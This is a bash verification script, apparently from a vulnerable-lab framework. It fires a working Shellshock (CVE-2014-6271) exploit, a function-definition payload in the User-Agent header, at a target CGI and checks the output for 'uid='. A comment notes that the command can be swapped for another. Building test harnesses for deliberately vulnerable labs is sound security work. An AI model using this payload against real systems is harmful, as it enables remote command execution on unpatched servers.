#!/usr/bin/env bash
#
# Ground-truth verification for the bash_cve_2014_6271 native vuln role.
#
# CONVENTION (every deploy_native role ships one of these):
#   Usage:  verify.sh <target_host> [port] [path]
#   Runs the role's ground-truth exploit against a deployed target and greps the
#   response for the vuln's success signal.
#   Exit 0 = exploit reproduced (PASS)   ·   Exit 1 = signal not found (FAIL)
#   Prints one PASS/FAIL summary line (parseable) + evidence.
#
# This vuln: bash 4.3 "Shellshock" (CVE-2014-6271) — OS command injection via bash's function-
# import parser. The target CGI (victim.cgi) runs under an unpatched bash; a request header is
# imported as a CGI environment variable, and a value shaped like a function definition executes
# the trailing command. Signal: `uid=` (from `id`).
set -uo pipefail

ROLE="bash_cve_2014_6271"
HOST="${1:?usage: verify.sh <target_host> [port] [path]}"
PORT="${2:-8080}"
PATH_="${3:-/victim.cgi}"
SIGNAL='uid='

# The User-Agent header becomes HTTP_USER_AGENT in the CGI env. The two leading `echo`s emit the
# blank line that ends the CGI headers so `id`'s output lands in the body. `id` is the command;
# change /usr/bin/id to run something else.
UA='() { :;}; echo; echo; /usr/bin/id'

URL="http://${HOST}:${PORT}${PATH_}"
OUT="$(curl -s --max-time 25 -H "User-Agent: ${UA}" "$URL" 2>/dev/null)"

if grep -q "$SIGNAL" <<<"$OUT"; then
  echo "PASS  ${ROLE}  ${HOST}:${PORT}  (signal: ${SIGNAL})"
  grep -o 'uid=[^ <]*' <<<"$OUT" | head -1
  exit 0
else
  echo "FAIL  ${ROLE}  ${HOST}:${PORT}  (signal '${SIGNAL}' not found)"
  echo "---- response (first 300 chars) ----"
  printf '%s\n' "${OUT:0:300}"
  exit 1
fi
